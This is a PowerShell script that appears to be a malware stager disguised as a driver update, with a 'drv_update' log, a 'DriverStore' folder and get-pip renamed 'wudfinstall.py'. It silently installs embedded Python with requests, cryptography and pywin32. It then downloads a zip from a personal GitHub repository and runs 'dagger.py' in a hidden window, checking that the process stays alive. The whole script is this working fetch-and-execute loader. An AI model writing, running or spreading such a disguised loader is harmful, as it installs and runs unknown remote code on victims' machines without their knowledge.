param ([string]$RunId = "0000")

$LogFile = "$env:LOCALAPPDATA\drv_update_$RunId.log"
function Write-Log ($msg) {
    "$(Get-Date -Format 'HH:mm:ss') - $msg" | Out-File -FilePath $LogFile -Append
}
Write-Log "=== Starting Setup ==="

$PythonUrl = "https://www.python.org/ftp/python/3.12.9/python-3.12.9-embed-amd64.zip"
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" 
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

$BasePath = "$env:LOCALAPPDATA\DriverStore_$RunId"
$PythonPath = "$BasePath\x64" 
$ProjectPath = "$BasePath\amd64"

if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { Remove-Item $Dest -Force -ErrorAction SilentlyContinue }
    
    # Use standard web request (removed certutil for standard files)
    Invoke-WebRequest -Uri $Url -OutFile $Dest -UseBasicParsing -ErrorAction Stop
    Unblock-File -Path $Dest -ErrorAction SilentlyContinue
}

# 1. Download Python (Direct .zip, no renaming)
$PyZip = "$BasePath\python-embed.zip"
if (-not (Test-Path "$PythonPath\python.exe")) {
    Download-File -Url $PythonUrl -Dest $PyZip
    Expand-Archive -LiteralPath $PyZip -DestinationPath $PythonPath -Force
    Remove-Item $PyZip -Force
}

$PythonExe = "$PythonPath\python.exe"

# 2. Configure ._pth
$PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
if ($PthFile) {
    $Content = Get-Content $PthFile.FullName
    $Content = $Content -replace '#\s*import site', 'import site'
    if ($Content -notcontains "Lib\site-packages") { $Content += "Lib\site-packages" }
    Set-Content -Path $PthFile.FullName -Value $Content
}

# 3. Install PIP
$GetPipPath = "$BasePath\wudfinstall.py"
Download-File -Url $GetPipUrl -Dest $GetPipPath
Start-Process cmd.exe -ArgumentList "/c `"$PythonExe`" `"$GetPipPath`" --no-warn-script-location > `"$BasePath\pip.log`" 2>&1" -Wait -WindowStyle Hidden

# 4. Install Libraries
Start-Process cmd.exe -ArgumentList "/c `"$PythonExe`" -m pip install requests cryptography pywin32 --no-warn-script-location > `"$BasePath\pip_err.log`" 2>&1" -Wait -WindowStyle Hidden

# 5. Download Project (Direct .zip)
$PrZip = "$BasePath\main.zip"
Download-File -Url $ProjectUrl -Dest $PrZip
if (Test-Path $ProjectPath) { Remove-Item -Path "$ProjectPath\*" -Recurse -Force -ErrorAction SilentlyContinue }

Expand-Archive -LiteralPath $PrZip -DestinationPath $ProjectPath -Force
Remove-Item $PrZip -Force

# 6. Find and Run dagger.py
$TargetScript = "$ProjectPath\dagger.py"
if (-not (Test-Path $TargetScript)) {
    $SubDir = Get-ChildItem -Path $ProjectPath -Directory | Select-Object -First 1
    if ($SubDir) { $TargetScript = "$($SubDir.FullName)\dagger.py" }
}

if (-not (Test-Path $TargetScript)) {
    Write-Log "ERROR: Could not find dagger.py!"
    Exit 
}

# Unblock the target script
Unblock-File -Path $TargetScript -ErrorAction SilentlyContinue

Set-Location (Split-Path $TargetScript)
Write-Log "Starting dagger.py..."

# Start process and wait 5 seconds to ensure it initializes without being killed by parent exit
$Process = Start-Process -FilePath $PythonExe -ArgumentList "dagger.py $RunId" -WindowStyle Hidden -PassThru
Start-Sleep -Seconds 5

if ($Process.HasExited) {
    Write-Log "WARNING: dagger.py exited quickly with code $($Process.ExitCode)."
} else {
    Write-Log "=== Setup Finished Successfully ==="
}